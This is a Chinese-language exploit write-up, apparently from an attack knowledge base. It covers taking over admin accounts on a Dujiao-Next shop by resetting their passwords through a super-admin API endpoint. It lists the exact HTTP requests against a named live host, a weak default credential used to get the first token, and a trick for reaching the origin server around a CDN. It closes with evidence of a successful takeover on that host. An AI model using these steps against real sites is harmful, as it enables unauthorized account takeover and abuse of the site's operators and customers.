# Dujiao-Next 超管 API 重置任意管理员口令 → 二超管账号接管

## 原理
后台超管 JWT 可调 PUT /api/v1/admin/authz/admins/{id}，body 里的 password 字段可直接改写目标管理员口令，无需原口令、无 2FA 校验。对开启 is_super 但 totp_enabled:false 的管理员执行后即以已知明文登录其账号，省掉离线 bcrypt 破解（本例估算轴 40h/109M）。

## 前置条件
- 超管 JWT（如弱凭据 admin/admin666 登录 /api/v1/admin/login 所得，见条目 dujiao-next-admin-weak-cred-jwt-full-db-export）
- 目标管理员的 id（列表端点 GET /api/v1/admin/authz/admins 可读，看 is_super / totp_enabled）
- 若域名套 CF，用 curl --resolve 源站直连

## 复现步骤

1) 枚举管理员，挑 totp_enabled:false 的目标：
```
GET /api/v1/admin/authz/admins HTTP/1.1
Host: faka.005077.xyz
Authorization: Bearer <admin JWT>
```
判据：200 {"status_code":0,"data":[...{"id":2,"is_super":true,"totp_enabled":false,"username":"svc_ops01"}]}

2) 重置目标口令为自定值：
```
PUT /api/v1/admin/authz/admins/2 HTTP/1.1
Authorization: Bearer <admin JWT>
Content-Type: application/json

{"password":"<新口令>","username":"svc_ops01"}
```
判据：200 {"status_code":0,"msg":"success","data":{"id":2,"username":"svc_ops01","is_super":true}}

3) 以新明文登录验证接管：
```
POST /api/v1/admin/login
{"username":"svc_ops01","password":"<新口令>"}
```
判据：status_code=0 且 data.user.id 与目标 id 一致；旧口令对照应 401。

## 失败常见原因
- body 只发 password 不带 username 等字段可能 4xx：按目标行原有字段全量提交更稳。
- 目标 totp_enabled:true 时登录需 OTP，重置口令后仍过不了 2FA，需先在管理端关 2FA。
- 非 is_super 的 JWT 调该接口应被拒（403/401），说明仅超管可用。
- 走 CDN 域名可能被边缘拦：--resolve 源站直连。

## 证据
task#15 finding#622，2026-11-14 源站直连实测：PUT admins/2 改口令 200 success；随后 svc_ops01 新口令登录 status_code=0 (user.id=2)；旧口令 admin666 对照 401。落盘：/opt/artex/data/tasks/15/i15296f/（login.json、admins.json）。